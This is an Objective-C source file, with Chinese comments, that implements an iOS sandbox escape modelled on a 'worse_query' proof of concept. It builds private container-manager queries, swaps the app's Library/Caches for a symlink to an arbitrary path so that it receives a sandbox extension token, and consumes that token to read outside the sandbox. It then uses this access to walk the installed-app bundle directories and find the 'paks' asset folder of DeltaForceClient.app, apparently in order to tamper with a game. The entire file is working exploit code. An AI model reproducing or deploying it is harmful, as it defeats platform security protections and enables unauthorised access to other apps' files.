//
//  SandboxEscape.m  (v3 —— 按 forcequitOS/worse_query 官方 PoC 对齐)
//
//  关键修正（v2 里全错了）：
//    · part 设置函数叫 container_query_operation_set_part，不是 container_query_set_part
//    · 必须调 container_query_operation_set_flags，iOS 26 和 27 的 magic number 不同
//    · set_group_identifiers 第二个参数是 xpc_string，不是 const char**
//    · 符号链接要在 query 配置完之后、get_single_result 之前建
//

#import <Foundation/Foundation.h>
#import <dlfcn.h>
#import <sandbox.h>
#import <sys/stat.h>
#import <dirent.h>
#import <fcntl.h>
#import <errno.h>
#import <string.h>
#import <unistd.h>
// theos 的 SDK 里没有 xpc 头，手写声明 + dlsym
typedef void *xpc_object_t;
typedef xpc_object_t (*fn_xpc_str)(const char *);
typedef void         (*fn_xpc_rel)(xpc_object_t);
static fn_xpc_str p_xpc_str = NULL;
static fn_xpc_rel p_xpc_rel = NULL;
static void LoadXpc(void) {
    if (p_xpc_str) return;
    void *h = dlopen("/usr/lib/system/libxpc.dylib", RTLD_LAZY);
    if (!h) h = RTLD_DEFAULT;
    p_xpc_str = (fn_xpc_str)dlsym(h, "xpc_string_create");
    p_xpc_rel = (fn_xpc_rel)dlsym(h, "xpc_release");
}
#import "SandboxEscape.h"

// ---- 私有符号类型 ----
typedef void   *(*fn_create)(void);
typedef void    (*fn_set_class)(void *, uint64_t);
typedef void    (*fn_set_idents)(void *, xpc_object_t);
typedef void    (*fn_set_part)(void *, uint64_t);
typedef void    (*fn_set_flags)(void *, uint64_t);
typedef void   *(*fn_get_single)(void *);
typedef void    (*fn_query_free)(void *);
typedef char   *(*fn_copy_token)(void *);
typedef int64_t (*fn_consume)(const char *);
typedef int     (*fn_release)(int64_t);

static fn_create     p_create = NULL;
static fn_set_class  p_set_class = NULL;
static fn_set_idents p_set_gid = NULL;
static fn_set_idents p_set_idents = NULL;
static fn_set_part   p_set_part = NULL;
static fn_set_flags  p_set_flags = NULL;
static fn_get_single p_get_single = NULL;
static fn_query_free p_query_free = NULL;
static fn_copy_token p_copy_token = NULL;
static fn_consume    p_consume = NULL;
static fn_release    p_release = NULL;

static NSMutableArray<NSNumber *> *gHandles = nil;
static NSString *gLastError = nil;

#define FLAGS_IOS26  0x0000000800000000ULL
#define FLAGS_IOS27  0x0000008000000000ULL

NSString *SELastError(void) { return gLastError ?: @""; }

static void setErr(NSString **err, NSString *msg) {
    gLastError = msg;
    if (err) *err = msg;
}

// 从多个库 + 全局表里找符号
static void *findSym(void **handles, int n, const char *name) {
    for (int i = 0; i < n; i++) {
        void *s = dlsym(handles[i], name);
        if (s) return s;
    }
    return NULL;
}

BOOL SEInit(NSString **err) {
    if (p_create && p_copy_token && p_set_part) return YES;
    if (!gHandles) gHandles = [NSMutableArray array];

    static void *handles[8];
    int n = 0;
    const char *libs[] = {
        "/usr/lib/system/libsystem_containermanager.dylib",
        "/usr/lib/libsystem_containermanager.dylib",
        "libsystem_containermanager.dylib",
        "/System/Library/PrivateFrameworks/ContainerManagerCommon.framework/ContainerManagerCommon",
        "/usr/lib/libcontainer.dylib",
        NULL
    };
    for (int i = 0; libs[i] && n < 7; i++) {
        void *h = dlopen(libs[i], RTLD_NOW | RTLD_LOCAL);
        if (h) {
            BOOL dup = NO;
            for (int k = 0; k < n; k++) if (handles[k] == h) dup = YES;
            if (!dup) handles[n++] = h;
        }
    }
    handles[n++] = RTLD_DEFAULT;

    p_create     = (fn_create)findSym(handles, n, "container_query_create");
    p_set_class  = (fn_set_class)findSym(handles, n, "container_query_set_class");
    p_set_gid    = (fn_set_idents)findSym(handles, n, "container_query_set_group_identifiers");
    p_set_idents = (fn_set_idents)findSym(handles, n, "container_query_set_identifiers");
    p_set_part   = (fn_set_part)findSym(handles, n, "container_query_operation_set_part");
    if (!p_set_part) p_set_part = (fn_set_part)findSym(handles, n, "container_query_set_part");
    p_set_flags  = (fn_set_flags)findSym(handles, n, "container_query_operation_set_flags");
    p_get_single = (fn_get_single)findSym(handles, n, "container_query_get_single_result");
    p_query_free = (fn_query_free)findSym(handles, n, "container_query_free");
    p_copy_token = (fn_copy_token)findSym(handles, n, "container_copy_sandbox_token");
    p_consume    = (fn_consume)findSym(handles, n, "sandbox_extension_consume");
    p_release    = (fn_release)findSym(handles, n, "sandbox_extension_release");

    NSMutableString *miss = [NSMutableString string];
    if (!p_create)     [miss appendString:@" query_create"];
    if (!p_set_class)  [miss appendString:@" set_class"];
    if (!p_set_part)   [miss appendString:@" operation_set_part"];
    if (!p_set_flags)  [miss appendString:@" operation_set_flags"];
    if (!p_get_single) [miss appendString:@" get_single_result"];
    if (!p_copy_token) [miss appendString:@" copy_sandbox_token"];
    if (!p_consume)    [miss appendString:@" sandbox_extension_consume"];

    if (miss.length) {
        setErr(err, [NSString stringWithFormat:@"%@（已打开 %d 个库）", miss, n]);
        return NO;
    }
    return YES;
}

// 当前进程能否直接访问（越狱/TrollStore 脱沙盒时为真）
static BOOL CanAccessDirectly(NSString *path) {
    const char *p = [path fileSystemRepresentation];
    if (!p) return NO;
    BOOL isDir = NO;
    [[NSFileManager defaultManager] fileExistsAtPath:path isDirectory:&isDir];
    if (isDir) {
        DIR *d = opendir(p);
        if (!d) return NO;
        closedir(d);
        return YES;
    }
    int fd = open(p, O_RDONLY);
    if (fd < 0) return NO;
    close(fd);
    return YES;
}

static void RestoreCaches(NSString *caches) {
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:caches error:nil];
    [fm createDirectoryAtPath:caches withIntermediateDirectories:YES attributes:nil error:nil];
}

// 核心：用一次 query 换目标路径的沙盒扩展
//   classID: 7=appGroup  1=自己的 app 容器
//   ident  : appGroup 的 group id，或自己的 bundle id
//   caches : 要替换成符号链接的那个 Library/Caches
static BOOL QueryEscape(uint64_t classID, NSString *ident, NSString *caches,
                        NSString *target, NSString **err) {
    uint64_t flags[2] = { FLAGS_IOS26, FLAGS_IOS27 };
    NSString *lastErr = nil;

    for (int fi = 0; fi < 2; fi++) {
        void *q = p_create();
        if (!q) { setErr(err, @"container_query_create 返回 NULL"); return NO; }

        p_set_class(q, classID);
        if (classID == 7 && p_set_gid) {
            LoadXpc();
            xpc_object_t x = p_xpc_str ? p_xpc_str([ident UTF8String]) : NULL;
            p_set_gid(q, x);
            if (p_xpc_rel && x) p_xpc_rel(x);
        } else if (p_set_idents) {
            LoadXpc();
            xpc_object_t x = p_xpc_str ? p_xpc_str([ident UTF8String]) : NULL;
            p_set_idents(q, x);
            if (p_xpc_rel && x) p_xpc_rel(x);
        }
        p_set_part(q, 3);              // 3 = Library/Caches
        p_set_flags(q, flags[fi]);

        // 配置完查询之后，再把 Caches 换成符号链接（用 POSIX + errno，失败能看到原因）
        const char *cpath = [caches fileSystemRepresentation];
        const char *tpath = [target fileSystemRepresentation];
        // 确保父目录存在
        NSString *parent = [caches stringByDeletingLastPathComponent];
        [[NSFileManager defaultManager] createDirectoryAtPath:parent
                                  withIntermediateDirectories:YES
                                                   attributes:nil error:nil];
        unlink(cpath);                       // 先清掉旧的（文件/链接/空目录）
        rmdir(cpath);                        // 目录也清
        if (symlink(tpath, cpath) != 0) {
            int e = errno;
            // 目录还存在就强制删一次
            [[NSFileManager defaultManager] removeItemAtPath:caches error:nil];
            if (symlink(tpath, cpath) != 0) {
                e = errno;
                if (p_query_free) p_query_free(q);
                setErr(err, [NSString stringWithFormat:@"建符号链接失败: %s (errno=%d)  链接=%s  目标=%s",
                             strerror(e), e, cpath, tpath]);
                return NO;
            }
        }

        void *res = p_get_single(q);
        if (!res) {
            RestoreCaches(caches);
            if (p_query_free) p_query_free(q);
            lastErr = [NSString stringWithFormat:@"flags=0x%llx 查询无结果", (unsigned long long)flags[fi]];
            continue;
        }
        char *tok = p_copy_token(res);
        if (!tok) {
            RestoreCaches(caches);
            if (p_query_free) p_query_free(q);
            lastErr = [NSString stringWithFormat:@"flags=0x%llx 拿不到 token", (unsigned long long)flags[fi]];
            continue;
        }
        int64_t h = p_consume(tok);
        free(tok);
        RestoreCaches(caches);
        if (p_query_free) p_query_free(q);

        if (h >= 0) {
            [gHandles addObject:@(h)];
            return YES;
        }
        lastErr = [NSString stringWithFormat:@"flags=0x%llx consume 失败 handle=%lld",
                   (unsigned long long)flags[fi], (long long)h];
    }
    setErr(err, lastErr ?: @"两种 flags 都失败");
    return NO;
}

BOOL SEGrantPath(NSString *targetPath, NSString **err) {
    // 0) 直连优先
    if (CanAccessDirectly(targetPath)) return YES;
    if (!SEInit(err)) return NO;

    NSFileManager *fm = [NSFileManager defaultManager];
    NSMutableArray<NSString *> *failures = [NSMutableArray array];

    // 1) 先试 App Group（class 7）—— 官方 PoC 的路径
    // 优先用签名真正给的那个 group（和 WQFiles 一样：签名给什么就用什么）
    NSString *gid = SEAppGroupID();
    if (!gid) {
        NSArray *groups = [[NSBundle mainBundle] objectForInfoDictionaryKey:@"AppGroups"];
        if (groups.count) gid = groups.firstObject;
    }
    if (!gid) {
        // 最后按 bundle id 猜一个
        NSString *bid = [[NSBundle mainBundle] bundleIdentifier];
        if (bid.length) gid = [@"group." stringByAppendingString:bid];
    }

    NSURL *groupURL = nil;
    @try { groupURL = [fm containerURLForSecurityApplicationGroupIdentifier:gid]; } @catch (NSException *e) {}
    if (groupURL) {
        NSString *caches = [[groupURL path] stringByAppendingPathComponent:@"Library/Caches"];
        [fm createDirectoryAtPath:[[groupURL path] stringByAppendingPathComponent:@"Library"]
      withIntermediateDirectories:YES attributes:nil error:nil];
        NSString *e = nil;
        if (QueryEscape(7, gid, caches, targetPath, &e)) return YES;
        [failures addObject:[NSString stringWithFormat:@"appGroup: %@", e]];
    } else {
        [failures addObject:[NSString stringWithFormat:@"appGroup %@ 容器不存在（签名没给 App Group）", gid]];
    }

    // 2) 再试自己的 app 容器（class 1）—— 不需要 App Group
    NSString *bid = [[NSBundle mainBundle] bundleIdentifier];
    if (bid.length) {
        NSString *lib = [NSHomeDirectory() stringByAppendingPathComponent:@"Library"];
        [fm createDirectoryAtPath:lib withIntermediateDirectories:YES attributes:nil error:nil];
        NSString *caches = [lib stringByAppendingPathComponent:@"Caches"];
        NSString *e = nil;
        if (QueryEscape(1, bid, caches, targetPath, &e)) return YES;
        [failures addObject:[NSString stringWithFormat:@"appContainer: %@", e]];
    }

    setErr(err, [failures componentsJoinedByString:@" | "]);
    return NO;
}


// ---- 运行时 entitlements（自动发现签名真正给的 App Group）----
typedef struct __SecTask *SecTaskRef;
typedef SecTaskRef (*fn_t_self)(CFAllocatorRef);
typedef CFTypeRef   (*fn_t_ent)(SecTaskRef, CFStringRef, CFErrorRef *);
static fn_t_self p_t_self = NULL;
static fn_t_ent  p_t_ent  = NULL;

static void LoadSecTask2(void) {
    if (p_t_self) return;
    void *h = dlopen("/System/Library/Frameworks/Security.framework/Security", RTLD_LAZY);
    if (!h) h = RTLD_DEFAULT;
    p_t_self = (fn_t_self)dlsym(h, "SecTaskCreateFromSelf");
    p_t_ent  = (fn_t_ent)dlsym(h, "SecTaskCopyValueForEntitlement");
}

// 返回签名真正授予的 App Group（没有就返回 nil）
NSString *SEAppGroupID(void) {
    LoadSecTask2();
    if (!p_t_self || !p_t_ent) return nil;
    SecTaskRef t = p_t_self(kCFAllocatorDefault);
    if (!t) return nil;
    CFTypeRef v = p_t_ent(t, CFSTR("com.apple.security.application-groups"), NULL);
    CFRelease(t);
    if (!v) return nil;
    NSString *res = nil;
    if (CFGetTypeID(v) == CFArrayGetTypeID() && CFArrayGetCount((CFArrayRef)v) > 0) {
        CFTypeRef s0 = CFArrayGetValueAtIndex((CFArrayRef)v, 0);
        if (CFGetTypeID(s0) == CFStringGetTypeID()) res = [NSString stringWithString:(__bridge NSString *)s0];
    }
    CFRelease(v);
    return res;
}

// 把所有 entitlements 打成可读字符串（诊断用）
NSString *SEDumpEntitlements(void) {
    NSMutableString *out = [NSMutableString string];
    NSString *g = SEAppGroupID();
    [out appendFormat:@"application-groups = %@", g ?: @"(空 —— 签名没给 App Group)"];
    NSArray *plistGroups = [[NSBundle mainBundle] objectForInfoDictionaryKey:@"AppGroups"];
    if (plistGroups.count) {
        [out appendFormat:@"\nInfo.plist AppGroups = %@", plistGroups];
    }
    return out;
}


NSArray<NSString *> *SEListDir(NSString *dir) {
    if (!SEGrantPath(dir, NULL)) return nil;
    return [[NSFileManager defaultManager] contentsOfDirectoryAtPath:dir error:nil];
}

NSString *SEResolvePaksDir(NSString **err) {
    NSFileManager *fm = [NSFileManager defaultManager];
    NSArray *bases = @[@"/private/var/containers/Bundle/Application",
                       @"/var/containers/Bundle/Application"];
    NSMutableArray *notes = [NSMutableArray array];

    for (NSString *base in bases) {
        // 直连
        NSArray *direct = [fm contentsOfDirectoryAtPath:base error:nil];
        if (!direct) {
            NSString *e = nil;
            if (SEGrantPath(base, &e)) direct = [fm contentsOfDirectoryAtPath:base error:nil];
            else [notes addObject:[NSString stringWithFormat:@"%@: %@", base, e]];
        }
        if (!direct) continue;

        for (NSString *d in direct) {
            NSString *app = [NSString stringWithFormat:@"%@/%@/DeltaForceClient.app", base, d];
            if (![fm fileExistsAtPath:app]) continue;
            NSString *paks = [app stringByAppendingPathComponent:@"cookeddata/deltaforce/content/paks"];
            if ([fm fileExistsAtPath:paks]) return paks;
            // 模糊找
            NSArray *sub = [fm subpathsAtPath:app];
            for (NSString *s in sub) {
                if ([s hasSuffix:@"/paks"] || [s isEqualToString:@"paks"]) {
                    NSString *p = [app stringByAppendingPathComponent:s];
                    BOOL isDir = NO;
                    if ([fm fileExistsAtPath:p isDirectory:&isDir] && isDir) return p;
                }
            }
            [notes addObject:@"找到 App 但没有 paks 目录"];
            break;
        }
    }
    setErr(err, notes.count ? [notes componentsJoinedByString:@" | "]
                            : @"遍历 Bundle 目录没找到 DeltaForceClient.app");
    return nil;
}
